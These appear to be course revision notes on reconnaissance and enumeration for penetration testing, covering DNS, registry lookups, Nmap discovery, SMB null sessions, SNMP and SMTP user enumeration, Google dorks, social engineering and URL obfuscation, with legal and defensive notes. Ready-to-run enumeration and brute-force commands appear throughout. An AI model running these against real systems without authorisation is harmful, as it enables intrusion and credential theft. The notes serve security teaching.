- **NYP's** name servers belong to **Akamai**; its **MX** points to **Microsoft 365**.
- **TXT** records carry verification tokens for **Microsoft, Cisco and Dynamics 365 Marketing** → **one query lists its cloud services**.
- **SPF** = **RFC 7208**; **DMARC** = **RFC 9989**.

```bash
dig example.com                 # A record
dig example.com MX              # mail servers   → provider = Microsoft 365?
dig example.com TXT             # SPF, DMARC, verification tokens
dig example.com NS              # who runs the DNS
dig +short example.com
dig @8.8.8.8 example.com        # ask a specific resolver
dig -x 202.12.95.1              # reverse lookup (PTR)
dig ANY example.com             # ⚠️ often minimal now (RFC 8482)
```

> **Quick check:** which record tells you who handles email? **MX.** What else reveals the same provider? **The SPF entry in a TXT record** (lists who may send mail), **verification tokens in TXT**, **CNAME records**, and **the IP registry record for the mail servers' addresses**.

### 4.16 IP registry lookups

An IP lookup goes to a **Regional Internet Registry** — **APNIC for Singapore** — also over **RDAP**.

| Field | What it gives |
|---|---|
| **Address range** | **Which addresses belong to the holder** → the **active-phase scope** |
| **Network name and organisation** | Who holds it |
| **Abuse contact** | **Where incident reports go** |
| **AS number** | The **autonomous system** that routes the range |

**Worked example 1 — `202.12.95.1` (NYP's name server), APNIC RDAP:**
- `202.12.94.0/23` — **512 addresses** → the block to **confirm with the client as scope**.
- **NETBLK-NYPNET202: Nanyang Polytechnic, Ang Mo Kio Campus**
- **ASSIGNED PORTABLE in SG** → **assigned by APNIC directly to NYP, not borrowed from an ISP**.
- **ORG-NP3-AP** = the registrant; **IRT-NYP-SG** takes **abuse reports**.
- NYP's own **AS17617 (NYP-AS-AP)** announces `202.12.95.0/24`.

**Worked example 2 — `151.101.3.10` (an address of nyp.edu.sg), ARIN RDAP:**
- `151.101.0.0/16` — **65,536 addresses**, **far bigger than NYP's** → **a provider's range**.
- **SKYCA-3** = the registrant; **DIRECT ALLOCATION** from ARIN to the provider.
- **AS54113** announces `151.101.0.0/22` → **Fastly's CDN** routes it.

> ⭐ **Key lesson:** the website finds **Fastly**, and the **MX record finds Microsoft 365** — **neither is NYP's range**. **A provider's range is not the client's to authorise.** Look up several hosts before setting scope.

```bash
whois 202.12.95.1
curl -s https://rdap.apnic.net/ip/202.12.95.1 | jq
```

### 4.17 Certificate transparency (CT)

| Question | Answer |
|---|---|
| **What it gives** | **Subdomain names from every publicly trusted TLS certificate** — **without a packet to the target** |
| **Where to search** | Public **CT logs** (**RFC 6962**, now **v2.0 in RFC 9162**), usually through **crt.sh** |
| **Example** | `crt.sh` holds **172 certificates for zonetransfer.me**, but they name **only 2 hosts**. **The zone itself has more than 40** → **combine CT with DNS** |
| **Its limit** | **Only names put on certificates** — internal hosts and names under a **wildcard** don't appear |

```
https://crt.sh/?q=%25.example.com
```
**Defence:** use a **wildcard certificate** and don't put internal host names on public certs.

### 4.18 PART 3 — Active information gathering

| Property | Detail |
|---|---|
| **Touches the target** | You send packets to the target's own systems, **and they answer** |
| **Shows in their logs** | It **can be logged and can trigger alerts** |
| **Stops short of exploitation** | You **ask questions; you don't break in** |
| **Legal** | **CMA 1993 s3** — knowingly causing a computer to perform a function to secure **unauthorised access**. Under **s2(5)**, access is unauthorised without consent for access **"of the kind in question"**. A **normal DNS lookup is ordinary use**; a **zone transfer attempt, a brute-force sweep or an SNMP community guess goes beyond it** |

> ⭐ **Get written authorisation that NAMES the targets AND the techniques. Practise only on lab machines or targets that invite it.**

### 4.19 Ping and ICMP probes

**ICMP = Internet Control Message Protocol** — carries **error and query messages**, each with a **numbered type**.

| Probe | Type | What a reply proves | When it helps |
|---|---|---|---|
| **Echo request → reply** | **8 → 0** | **Up and reachable** (the gap = **round-trip time**) | The first check on any host — but **many hosts and firewalls block it** |
| **Timestamp request → reply** | **13 → 14** | **Up, even if it ignored echo** (it asks for the host's clock) | Admins who block echo **often forget other ICMP queries** |
| **Address mask request → reply** | **17 → 18** | **Up** (it asks for the subnet mask) | **Rarely answered**: **RFC 6918 deprecated both in 2013** |

**An echo reply copies the request's data**, so it can be **matched and timed**.
> ⭐ **No reply means UNKNOWN, not DOWN.** A host that ignores ICMP can still run services.

### 4.20 Traceroute and TTL

Every IP packet carries a **TTL (time to live)**. **Each router lowers it by one**; the router that brings it to **zero** **drops the packet** and returns **ICMP time exceeded (type 11)**. **Raising the TTL by one per round reveals each hop.**

| OS | Default probe |
|---|---|
| **Linux** | **UDP** |
| **Windows (`tracert`)** | **ICMP echo** |
| Both | Can use **TCP probes that firewalls let through** |

**Rows of `* * *`** = those hops send **no reply** → often **the point where filtering starts**.

```bash
traceroute example.com          # Linux, UDP
traceroute -T -p 443 example.com # TCP probe
tracert example.com             # Windows
```

### 4.21 ⭐ Nmap host discovery — the 4 probes

| Probe | Flag | Why an answer proves the host is up |
|---|---|---|
| **ICMP echo request** | `-PE` | The classic ping: an echo reply means the host is up |
| **TCP SYN to port 443** | `-PS443` | **SYN/ACK (open) or RST (closed)** — **any answer counts** |
| **TCP ACK to port 80** | `-PA80` | **Gets past firewalls that drop unexpected ACKs.** A live host answers an unexpected ACK with **RST** |
| **ICMP timestamp request** | `-PP` | A **second ICMP query**, sometimes allowed when echo is blocked |

- **Nmap sends all four to every address**, so it finds hosts that **ignore ping**.
- **Without root rights** it makes **full TCP connections to ports 80 and 443** instead.
- **If a host drops every probe**, Nmap can **skip discovery and treat every address as up** (`-Pn`).
- **The output is the live-host list** — every later scan runs against it.

**Host-discovery flags cheat sheet**

| Flag | Meaning |
|---|---|
| `-sn` | **Ping scan only** — host discovery, **no port scan** |
| `-Pn` | **Skip host discovery** — treat every host as up (use when ICMP is blocked) |
| `-PS<ports>` | TCP **SYN** ping |
| `-PA<ports>` | TCP **ACK** ping |
| `-PE` / `-PP` / `-PM` | ICMP **echo** / **timestamp** / **address mask** |
| `-PR` | **ARP** ping (default on the local Ethernet) |
| `-sL` | **List scan** — just resolve names, send nothing |
| `-n` | **No DNS resolution** (faster, quieter) |

```bash
nmap -sn 192.168.1.0/24         # ping sweep, no ports
nmap -sn -PS22,80,443 10.0.0.0/24
nmap -Pn -p 80,443 10.0.0.5      # skip discovery
```

### 4.22 Ping sweeps
1. **Take a range** — a `/24` holds **254 usable addresses**.
2. **Probe each address** — one ICMP echo request per address, **sent in parallel** (also called **ICMP scanning**).
3. **Keep the repliers** — every address that answers goes on the **live-host list**.

- It is **NOT one broadcast message**: since **RFC 2644 (1999)** routers **drop network-directed broadcasts by default**, so a sweep sends a **separate probe to every address**.
- Because the probes **don't wait for each other**, a sweep covers a range **quickly**.
- **A sweep is simple but NOT accurate**: a host behind a firewall that drops ICMP **stays silent while alive**. **Treat the list as a MINIMUM**, then add **TCP and ARP** probes.

### 4.23 ⭐ ARP discovery (the LAN's secret weapon)

```
1. WHO HAS?  The asker BROADCASTS an ARP request to every device on the segment:
             which hardware (MAC) address owns this IP?
2. IS AT     The owner of that IP sends an ARP reply STRAIGHT BACK with its MAC.
3. CACHED    Both sides store the IP-to-MAC mapping in their ARP tables; traffic flows.
```

- **ARP (Address Resolution Protocol)** maps an **IP address → MAC address** needed to deliver a frame (RFC 826).
- ⭐ **A host can block ping, but it CANNOT ignore ARP and still talk on the network.**
- **ARP broadcasts stay inside ONE segment** → this **only works on your own LAN**.
- **ARP has NO authentication** — a host accepts the mapping it is told. **That is why ARP poisoning (L09) works.**

| Tool | How it finds hosts |
|---|---|
| **netdiscover** | **Active mode** sends ARP requests across a range; **Passive mode** sends **nothing** and only **listens** to the ARP traffic of others |
| **arp-scan** | Sends ARP requests to **every address on the local subnet** and **names each device's vendor from its MAC prefix (the IEEE OUI)** |
| **Nmap** | Uses **ARP by default** for targets on the local Ethernet — **"almost always faster and more effective"** than IP probes |

**All three ask the same question the OS does, so the replies are hard to suppress.** Passive listening sends **no packets**, but **only finds hosts that happen to talk while you listen**.

```bash
netdiscover -r 192.168.1.0/24      # active
netdiscover -p                     # passive
arp-scan -l                        # local subnet, with vendor names
nmap -sn 192.168.1.0/24            # uses ARP automatically on the LAN
```

> **Quick check:** plugged into the client's LAN, ping finds **12** hosts but ARP discovery finds **19**. Why? **The 7 extra hosts drop ICMP, but no host can ignore ARP and still talk on the LAN.**
> Would ARP work against their servers in another city? **No — ARP does not cross routers.** For remote servers use **Nmap's IP probes (ICMP + TCP SYN and ACK)**.

### 4.24 Other network mapping tools

| Tool | What it adds |
|---|---|
| **Angry IP Scanner** | Open-source, cross-platform scanner with a **GUI**: sweeps a range and lists hosts and ports that answer |
| **ICMPQuery** | Sends **ICMP timestamp and address mask** queries, for hosts that ignore echo |
| **hping / hping3** | **Builds custom ICMP, UDP and TCP packets** and reads the replies — probes **how a firewall rule treats a given packet** |
| **Maltego** | Draws **relationships between domains, hosts and people as a graph** |
| **Recon-ng** | A **web reconnaissance framework**: independent **modules** pull host names and addresses from public services |
| **Cheops-ng** | **Unmaintained** — Nmap now covers it |

- **The first three (probes) tell you what ANSWERS.**
- **Maltego and Recon-ng (public data) tell you what EXISTS, with no packet sent.**
- ⭐ **Combine both layers: a host that appears in public data but never answers a probe is still a lead.**

### 4.25 Port and service scanning (intro — L06 goes deep)

| State | Meaning |
|---|---|
| **Open** | An application is **listening and accepts** the connection |
| **Closed** | The host **answered**, but **nothing is listening** on that port |
| **Filtered** | A **firewall blocked the probe**, so the port's state is **unknown** |

- **A port scan asks each port on a live host which of these three it is.**
- The result is **the map of services** the rest of the test works on; **enumeration (L05) starts from it.**
- **Nmap's default scan checks the 1,000 most common ports**, picked by **how often they are found open**.

**Common ports used in this lecture:**
`21 FTP` · `22 SSH/SCP` · `23 Telnet` · `25 SMTP` · `53 DNS` · `80 HTTP` · `137–139 NetBIOS` · `161 SNMP` · `443 HTTPS` · `445 SMB`

> "Malicious" ports on the chart: **31337 = Back Orifice** — trojans once used it.

### 4.26 Week 4 THM rooms — what they drill

| Room | Core skills |
|---|---|
| **Passive Reconnaissance** | `whois`, `nslookup`, `dig`, **crt.sh**, **DNSDumpster**, **Shodan**, theHarvester, Wayback Machine; difference between passive and active |
| **Google Dorking** | `site:`, `filetype:`, `intitle:`, `inurl:`, `intext:`, `cache:`, `-` exclusions, the OR pipe operator, quoting, wildcards; finding exposed docs, login pages, directory listings, `.git`, cameras |
| **Red Team Recon** | The full recon workflow: **whois / RDAP**, `nslookup`, `dig` (+ `AXFR`), DNSDumpster, **crt.sh**, Shodan, **theHarvester**, **Recon-ng**, **Maltego**, Wayback; **Google dorks**; **metadata/EXIF**; **social media OSINT**; threat-intel sources (**VirusTotal**, **MITRE ATT&CK**); how recon maps onto the **Kill Chain** and **ATT&CK Reconnaissance** |

**Dork patterns worth recognising in an MCQ:**
| Goal | Dork |
|---|---|
| Exposed documents | `site:example.com filetype:pdf\|docx\|xlsx` |
| Open directory listing | `intitle:"index of" site:example.com` |
| Login/admin pages | `inurl:admin\|login site:example.com` |
| Config / secrets | `filetype:env\|cfg\|ini site:example.com` |
| Emails on the site | `site:example.com "@example.com"` |
| Excluded host | `site:example.com -site:www.example.com` |

### 4.27 L04 recap line
**What is it:** entry points, the organisation, the technical map, weak points — **plus patterns**.
**Three ways:** passive (no contact) · active (packets) · social (people). **PTES levels 1–3.**
**Passive:** archives, public records, WHOIS/RDAP, **registries**, **CT logs**, **Google dorks**, DNS records.
**Active:** ping (ICMP 8/13/17) · traceroute (TTL) · **Nmap 4 probes** · **ping sweep** · **ARP on the LAN** · port scanning.

---

## 5. WEEK 5 — INFORMATION GATHERING 2 (L05)

**Where L04 left you:**

| Stage | What L04 gave you | What this session does with it |
|---|---|---|
| **Passive** | Domains, address ranges, subdomain names | Gives the **names to query in DNS enumeration** |
| **Network discovery** | Live hosts and paths | Gives the **hosts whose services we interrogate** |
| **Port scanning** | Open ports and the common ports chart | Tells us **which service (DNS, SMB, SNMP, SMTP) each open port offers** |

> **Enumeration turns "this port is open" into "these are the users, shares and names behind it".**

### 5.1 ⭐ What enumeration is

**Definition (EC-Council):** *"connecting to a service and querying it to extract valid usernames, machine names, shares, directory names and other information."* (NIST uses the word but doesn't define it.)

| Service | What enumeration gets |
|---|---|
| **DNS** | **Host names** |
| **SMB** | **Users, groups, shares, password policy** |
| **SNMP** | **Device details, interfaces, routes, connections** |
| **SMTP** | **Valid users and email addresses** |

**Every service you enumerate was found by host discovery and a port scan.**

### 5.2 DNS enumeration

| Question | Answer |
|---|---|
| **The aim** | **Find EVERY host name the target has**, because names reveal roles such as **mail, vpn, dev** |
| **Not a normal lookup** | L04 **read public records through a resolver**; here you **question the target's own name servers** |
| **Three techniques** | **Forward lookup brute force**, **reverse lookup brute force**, **zone transfer** |
| **Then** | How a zone transfer is **stopped**, and the **tools** that automate each technique |

**Legality:** a normal DNS lookup is **ordinary use**. A **zone transfer attempt, a brute-force sweep or any run of guesses goes beyond it** — under **s2(5) CMA** that needs consent for access *"of the kind in question"*, and **every guess can appear in the target's logs**, which makes DNS enumeration **active**.

### 5.3 ⭐ Forward lookup brute force (4 steps)
```
1. WORDLIST          → 2. QUERY                → 3. RESOLVE or NXDOMAIN  → 4. CHAIN TO THE REGISTRY
   Likely host names     Ask the target's DNS       A name that resolves        Look up each address found
   (www, mail, vpn,      about each name,           exists; the rest return     in APNIC to learn the
   dev) from lists       one by one                 NXDOMAIN                    whole range
   like SecLists
```
- **Guesses names and keeps the ones that resolve** → works **even when the zone itself is protected**.
- **Each guess is a query that reaches the target's name server** → **active, and can appear in its logs**.
- **Chain:** one discovered address for `vpn` leads to a **registry record** showing the **address block** the organisation owns, which **widens the scope for later scans**.

### 5.4 Reverse lookups and AXFR

| Technique | Detail |
|---|---|
| **Reverse lookup brute force** | Ask for the **PTR record of every address in the registry range**; the names **hint at each host's role**. **Mail servers almost always show up**, because **Gmail and Yahoo require valid reverse DNS on sending addresses** |
| **IPv6 cannot be swept** | A single IPv6 **/48 holds 2⁸⁰ addresses** → reverse brute force **works for IPv4 ranges only** |
| **Zone transfer (AXFR)** | The **primary server copies its whole zone to a secondary**; **if it answers anyone, you receive EVERY record, internal names included** |
| **IXFR** | The **incremental** copy: the secondary sends its **outdated SOA serial number** and receives **only the changes** |

**Example:** `zonetransfer.me`, a training domain **left open on purpose**, returns **52 records** — including **office hosts, a VPN, an internal sub-zone and a staff phone number**.

> ⭐ **A transfer doesn't get you in, but it maps the network.** A leaked internal zone is **the finding**: it hands an attacker the internal layout **without a single exploit**.

```bash
dig axfr @ns1.zonetransfer.me zonetransfer.me
dig axfr @10.0.0.5 example.com
dnsrecon -d example.com -t axfr
fierce --domain example.com
```

### 5.5 ⭐ Stopping zone transfers (defence — likely SAQ material)

| Control | How it works | Why |
|---|---|---|
| **`allow-transfer`** | **List only the named secondary servers**; **BIND 9.20 disables outgoing transfers until you set it** | Default-deny |
| **TSIG** | **Shared-secret authentication** of each transfer request (**RFC 8945**) | Because **IP addresses can be spoofed** |
| **XoT (zone transfer over TLS)** | **Encrypts** the transfer (**RFC 9103**) | Because **TSIG adds no confidentiality** |
| **Hidden primary** | The primary accepts transfers only from a **set list of secondaries** and is **not named in public NS records** | Removes the obvious target |
| **Split-horizon DNS** | **Answers internal and external clients differently**, so **internal host names never sit on public servers** | NIST **SP 800-81r3** recommends this separation, with **different names for internal and external zones** |

### 5.6 DNS enumeration tools

| Tool | What it does |
|---|---|
| **dig** | Asks **any record type from any server you choose**; **can request a zone transfer** |
| **nslookup** | Simple queries; **on every Windows machine** |
| **host** | **Short, readable answers** |
| **dnsrecon** (actively maintained) | **Standard records, zone transfer attempts, wordlist brute force, reverse range sweeps, certificate transparency search** |
| **dnsenum, fierce** | Similar automation; **fierce tries a zone transfer first, then brute force** |

```bash
dnsrecon -d example.com -t std        # standard records
dnsrecon -d example.com -t brt -D /usr/share/wordlists/subdomains.txt
dnsrecon -d example.com -t axfr
dnsrecon -d example.com -t rvl -r 192.168.1.0/24   # reverse lookup range
dnsenum example.com
fierce --domain example.com
```
> Asking for **ANY** no longer returns everything: servers may send a **minimal answer (RFC 8482)**, so **ask for each record type by name**.

### 5.7 ⭐ SMB — what it is

| Part | Meaning |
|---|---|
| **Client and server** | An **SMB server shares files, printers and named pipes**; an **SMB client connects to those shares** and sends requests |
| **Shares** | **Named folders and resources** a server offers, **each with its own permissions** |
| **Hidden administrative shares** | Windows creates **`C$`** (drive root), **`ADMIN$`** (remote administration) and **`IPC$`** (**named pipes between programs — cannot be deleted**) |
| **Dialects and signing** | Client and server agree on the **highest dialect** both support, from **SMB1 to SMB 3.1.1**; **signing protects each message** |

- Microsoft calls **SMB (Server Message Block)** *"a network file sharing protocol"*.
- **Every Windows machine runs BOTH the client and the server parts.**
- **Samba** provides SMB on **Linux and NAS boxes** → **almost every network has SMB hosts to enumerate.**

### 5.8 NetBIOS vs SMB direct hosting

| | **NetBIOS over TCP/IP (NBT)** | **SMB direct hosting** |
|---|---|---|
| **Ports** | **UDP 137–138 and TCP 139** | **TCP 445** |
| **Role** | An **older naming service and session transport** that SMB1 and CIFS ran on | **SMB 2.0.2 and later run straight over TCP**, with **no NetBIOS layer** |
| **What enumeration gets** | **Computer names, the workgroup or domain, logged-in users** | **Shares, users, groups, password policy, OS, dialect and signing status** |

- **CIFS (Common Internet File System) is a DIALECT of SMB, not a separate Linux protocol.** ⚠️ classic MCQ trap.
- Microsoft lists **removing "the less secure NetBIOS protocol as a method of attack"** as a benefit of direct hosting → **a modern network may answer only on 445**.

### 5.9 ⭐ SMB attack surface

| Attack | What it gives the attacker | Taught in |
|---|---|---|
| **Null session** | An **anonymous `IPC$` connection** that lists **users, groups, shares and password policy** | **L05** |
| **Guest or anonymous shares** | **Files anyone can read without a password** where guest access is on | **L05** |
| **RID cycling** | A **list of user accounts**, by asking the host to **translate account identifiers (RIDs) into names** | **L05** |
| **Relay when signing is not required** | A **captured NTLM login passed on to another host** to run code there | L09 |
| **SMBv1 remote code execution (MS17-010)** | **Code execution with no login**; **WannaCry spread this way through EternalBlue in 2017** | L09 |
| **Password spraying** (on 445) | One **common password tried against many accounts** to **avoid lockouts** | L09/L10 |

**Enumeration shows which rows apply:** the **dialect** tells you if **SMBv1 is on**; the **signing status** tells you if **relay is possible**.

### 5.10 ⭐ Null sessions

| | Detail |
|---|---|
| **What it is** | An SMB connection to the **`IPC$` share with an EMPTY username and password** |
| **What it gives** | **Users, groups, shares, the password policy and the domain name**, through queries to the **SAMR and LSA** services |
| **Windows defaults** | **Restricted by default since XP and Server 2003** (`RestrictNullSessAccess`); **SMBv1 not installed by default since Windows 10 1709** |
| **Where it still turns up** | **Samba servers, domain controllers, and old devices and NAS still running SMBv1** |

- ⭐ **A null session is an SMB weakness, NOT a NetBIOS one.**
- **Samba's `restrict anonymous` setting defaults to 0**, and a share with **guest access enabled removes the protection** → a null session can query users and shares there.
- **Domain controllers are OUTSIDE the Windows policy on anonymous SAM enumeration.**

### 5.11 SMB enumeration tools

| Tool | What it does | What it reveals |
|---|---|---|
| **nbtscan** | Scans a range for **NetBIOS names** | **Computer names and logged-in users** |
| **enum4linux-ng** | Runs **null-session queries** and, when asked, **RID cycling** | **Users, groups, shares, password policy, OS information** |
| **NetExec (nxc)** | Tests **null sessions and guest access across many hosts** | **Shares, users, groups, password policy, signing status** |
| **smbclient** | **Connects to a server** and lists what it offers | **The shares and what is inside them** |
| **Metasploit** | Modules **nbname** and **smb_version** | NetBIOS names; **the SMB version of each host** |

```bash
nbtscan 192.168.1.0/24
enum4linux-ng -A 192.168.1.10
enum4linux-ng -A -R 192.168.1.10          # with RID cycling
smbclient -L //192.168.1.10 -N            # list shares, no password
smbclient //192.168.1.10/share -N         # connect to a share
smbclient //192.168.1.10/share -U user    # authenticated
smbget -R smb://192.168.1.10/share        # recursive download
nxc smb 192.168.1.10 -u '' -p ''          # null session
nxc smb 192.168.1.10 -u guest -p '' --shares
nmap --script smb-os-discovery,smb-enum-shares,smb-enum-users -p445 192.168.1.10
nmap --script smb-vuln-ms17-010 -p445 192.168.1.10   # EternalBlue check
```

> **A host's SMB answers also give its NAME, DOMAIN and OPERATING SYSTEM.** Where a null session works, **the password policy tells you how many guesses a later attack can make** (lockout threshold!).

### 5.12 ⭐ SNMP architecture and versions

```
MANAGER  ⇄  AGENT  →  MIB
The mgmt     Software on the router,   The database of managed objects
station that switch, printer or        and settings that the agent exposes
sends        server that answers
requests
```
**RFC 3411** names the roles: a **manager** sends commands, an **agent** responds, and requests and replies refer to objects that the **MIB (management information base)** defines. ⭐ **Whatever the MIB exposes, an attacker with access can read.**

| Version | How it protects access | Status |
|---|---|---|
| **SNMPv1** | **Community string in PLAIN TEXT** | Historic: **"fundamentally insecure"** |
| **SNMPv2c** | **Community string in PLAIN TEXT** | Historic: **"fundamentally insecure"** |
| **v3 noAuthNoPriv** | A **user name only** — no authentication, no encryption | **The weakest v3 level** |
| **v3 authNoPriv** | **Authenticated** messages, **not encrypted** | **Integrity without secrecy** |
| **v3 authPriv** | **Authenticated AND encrypted** | **The level to use on most devices** |

- **Vendor defaults: `public` for read-only, `private` for read-write.** ⭐
- **SET requests CHANGE configuration.**
- On **v1 and v2c an adversary can SNIFF the string off the network**.
- **CISA advisory AA25-239A (2025):** many compromised devices used **"public" and "private"**.

**What SNMP reveals**

| Data | Detail |
|---|---|
| **System description (`sysDescr`)** | **Device model, operating system and firmware** |
| **Interfaces and routes** | Network interfaces, addresses, **the routing table** → shows the surrounding network |
| **Connections and ports** | **Open TCP connections and listening TCP/UDP ports** |
| **Software and users** | On some systems, **installed software, shares and user accounts** |

**SNMP runs on UDP 161 → a UDP scan is needed to find it.**

```bash
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt 192.168.1.10
snmpwalk -v1 -c public 192.168.1.10
snmpwalk -v2c -c public 192.168.1.10 1.3.6.1.2.1.1     # system group
snmp-check 192.168.1.10 -c public
snmpwalk -v3 -l authPriv -u user -a SHA -A 'authpass' -x AES -X 'privpass' 192.168.1.10
nmap -sU -p161 --script snmp-info,snmp-brute 192.168.1.10
```
Metasploit modules: **snmp_enum, snmp_enumshares, snmp_enumusers, snmp_login**.

### 5.13 SMTP enumeration

| Question | Answer |
|---|---|
| **What SMTP does** | The **Simple Mail Transfer Protocol** is how mail servers **accept and pass on email**, usually on **port 25** |
| **Link to DNS** | The **MX record names the domain's mail servers** → **the DNS finding is where SMTP work starts** |
| **Servers must know their users** | A server has to decide **for each recipient whether to accept or reject** the message |
| **Why that is a leak** | ⭐ **Valid usernames are half of a login, and valid addresses are phishing targets** |

**That decision is the weakness.** A mail server that **answers differently for a real mailbox and a made-up one** tells a stranger **which accounts exist** — and **nothing has to be exploited to learn it**.

| Command | What happens | What it gives you |
|---|---|---|
| **VRFY / EXPN** | Verify a user / expand a mailing list | **Often disabled**: RFC 5321 allows it, and the server then answers **252 ("can't verify")** |
| **RCPT TO** | Start a message and name a recipient | **Most servers, Postfix by default, reject unknown recipients: 250 = exists, 550 = doesn't** |

```bash
smtp-user-enum -M VRFY -U users.txt -t 192.168.1.10
smtp-user-enum -M RCPT -U users.txt -D example.com -t 192.168.1.10
smtp-user-enum -M EXPN -u admin -t 192.168.1.10
nmap --script smtp-commands,smtp-enum-users -p25 192.168.1.10
```
> ⚠️ **Catch-all domains accept every address → they give FALSE POSITIVES.**

### 5.14 ⭐ Enumeration at a glance (memorise this table)

| Service | Port | Technique | Tools | What you get |
|---|---|---|---|---|
| **DNS** | 53 | Brute force, **reverse sweep**, **zone transfer** | dig, dnsrecon, dnsenum, fierce | **Host names and addresses** |
| **SMB** | **TCP 445** (NetBIOS **137–139**) | **Null session**, RID cycling | nbtscan, enum4linux-ng, NetExec, smbclient | **Users, groups, shares, password policy** |
| **SNMP** | **UDP 161** | **Default community string** | onesixtyone, snmpwalk, snmp-check | **Device and OS, interfaces, routes, connections; users on some systems** |
| **SMTP** | **25** | **VRFY, EXPN, RCPT TO** | smtp-user-enum, Metasploit | **Valid users and addresses** |

> ⭐ **Misconfigured services give away the most, and those are the findings to report. Three of the four can hand you USERNAMES for the password attacks later in the module.**

> **Quick check:** a zone transfer is **refused** — name two other ways to find host names.
> **Forward lookup brute force** (ask DNS about each name in a wordlist, keep the ones that resolve) · **reverse PTR sweep** (ask for the name behind every address in the registry range) · **certificate transparency** (subdomain names from public certs) · **search engines with `site:`**. **A refused transfer closes one door; each of these still maps the hosts.**

### 5.15 PART 5 — Social engineering

**Definition (NIST):** *"The act of deceiving an individual into revealing sensitive information, obtaining unauthorized access, or committing fraud by associating with the individual to gain confidence and trust."*

| | Detail |
|---|---|
| **When** | **Before** an attack (gather information or a password), or **during** one (get past a control) |
| **How** | Exploits **trust and helpfulness**, by **phone, internet or in person** |
| **NOT "the weakest link"** | The **UK NCSC**: **blaming users doesn't work**; spotting every phish is **not their job**. People **detect and report**, behind technical controls |

**Fraud is in the definition** — which matters in Singapore, where **most losses are scams**. **Attackers target people because people have AUTHORITY and ACCESS.**

### 5.16 Human-based vs computer-based

| | **Human-based** | **Computer-based** |
|---|---|---|
| **Contact** | **Direct**: in person or on the phone | **Technology delivers the lure** |
| **Examples** | **Impersonation, help-desk calls, shoulder surfing, dumpster diving** | **Phishing, smishing, fake pop-ups, lookalike sites** |

Some courses add a **third kind, mobile-based**. ⚠️ **Treat the split as a classroom convenience, not a standard** — **NIST classifies by MEDIUM (analog or digital)**, and **real attacks mix them**.
*Example: **Scattered Spider** used SMS, phone calls, SIM swaps and lookalike domains in the same campaign.*

### 5.17 Human-based techniques

| Technique | Detail |
|---|---|
| **Impersonation — new employee** | Claims to have just joined, or to be a researcher, and **asks for help getting around** |
| **Impersonation — repair person / cleaner / contractor** | **A role that explains why a stranger is inside the building** |
| **Impersonation — important user** | Poses as a **manager or executive** to push lower-level staff (e.g. the help desk) into helping |
| **Pretext** | ⭐ The **invented story that makes the request sound normal**. MITRE ATT&CK calls the technique **Impersonation (T1656)** |
| **Third-party authorisation** | *"X approved this"* — claims permission from **someone who cannot be reached to check** |
| **Help-desk calls: posing as IT** | Phone calls or SMS **posing as IT or help-desk staff**, to obtain credentials |
| **Help-desk calls: posing as an employee** | Asks **IT to reset the password and move the employee's MFA to a device the attacker controls** |
| **Layered calls** | **Several calls**: the first to **learn the help desk's reset steps**, later ones to **use them** |
| **SIM swap** | Persuading a **carrier to move a victim's phone number** to the attacker's SIM |
| **Shoulder surfing** | **Watching a person type a password or PIN** — from behind them or across a room |
| **Dumpster diving ("trashing")** | **Searching what an organisation throws away** |

**What the bin gives:** **network diagrams and system documentation** that map the target, plus **credentials written on paper**.
**Sticky-note passwords:** credentials written on paper and left on a desk.
*Kevin Mitnick describes dumpster diving at a Pacific Bell building in his memoir* **Ghost in the Wires** (2011).
⭐ **Shredding paper and clearing desks stops both.**

> **An impersonator who gets inside can read what is lying on desks, in bins and on unlocked screens.** **Authority works because junior staff are reluctant to question a senior person** — the attacker supplies the title and **lets the victim do the rest**.
> ⭐ **A convincing pretext is built from PASSIVE findings: names, roles and terms from L04 Part 2.**

**Help desks are good targets because they are TRAINED TO HELP.** CISA's Scattered Spider advisory documents **both directions** (posing as IT, and posing as an employee).

### 5.18 Computer-based techniques

| Technique | How it works |
|---|---|
| **Malicious email attachment** | A **specially crafted email** entices the victim to open an attachment that **carries malicious code** |
| **Keylogger** | Code the attachment installs to **record keystrokes and capture passwords** |
| **Virus, trojan and worm** | Other malware a crafted email can carry to the target system |
| **Pop-up windows** | **Special offers or free items** encourage a user to install malware without realising |
| **Fake alerts → tech-support scams** | A pop-up says a virus was found and **shows a phone number**; the victim **calls and hands over remote access** |
| **Phishing** | An email **posing as a bank or trusted sender** sends the victim to a **fake site that captures what they type** |
| **Smishing and chat-app lures** | **Text messages and messaging apps** (Teams, Signal, WhatsApp); **small screens make bad URLs hard to spot** |
| **QR-code phishing (quishing)** | Codes lead to **fake sites**, or a **genuine merchant code is swapped** so payment goes to the attacker's bank |
| **MFA push bombing** | **Floods a user with approval requests until they tap accept** (**ATT&CK T1621**, Multi-Factor Authentication Request Generation) |
| **Business Email Compromise (BEC)** | **Impersonates an executive or supplier to redirect payments** |

**Numbers:**
- **Tech-support fraud: over US$2.1 BILLION (FBI 2025)** — the **third-largest** IC3 category. *The old fake-antivirus pop-up has become a call-centre scam.*
- **BEC: over US$3 BILLION lost in 2025** (FBI).
- **Singapore: 6,264 phishing scam cases in 2025, ~S$39.9 million lost** — mostly **card details and OTPs** handed over.
- ⭐ **81.8% of all scams that year were SELF-EFFECTED TRANSFERS** — victims were **deceived into making the payment themselves**.

> **Many losses come from the victim PERFORMING the transaction, so technical controls alone do not stop them.**
> **All three of phishing/smishing/QR move the victim from a message they trust to somewhere the attacker controls** — the channel changes, the lure stays the same.

### 5.19 ⭐ URL obfuscation

Using the documentation address `192.0.2.10`:

| Trick | Example | How it fools you |
|---|---|---|
| **IP address in the link** | `http://192.0.2.10/` | **A number where a domain name should be hides who owns the site** |
| **Decimal notation** | `a·256³ + b·256² + c·256 + d` → `192·256³ + 0·256² + 2·256 + 10 =` **3221225994** | `http://3221225994/` looks like a random number |
| **Hexadecimal notation** | Each octet in hex: `C0, 00, 02, 0A` → **`0xC000020A`** | `http://0xC000020A/` |
| **Percent-encoding** | `%77%77%77` decodes to **`www`** | The URL looks scrambled but resolves normally |

- The **WHATWG URL Standard**, which browsers follow, **still accepts decimal and hex hosts and decodes percent-encoded host names**, and treats them as **non-fatal validation errors**.
- **Browser conformance tests confirm a single decimal number such as `4294967295` resolves to an address.**
- ⭐ **A padlock does not help, because certificates are issued to NAMES.**

### 5.20 Lookalike links and shorteners

| Trick | How it fools you |
|---|---|
| **Homograph (IDN) domain** | A **Cyrillic "а" replaces the Latin "a"**. Chromium **shows the name in punycode (its ASCII form)** when it **mixes scripts** or is a **whole-script lookalike** |
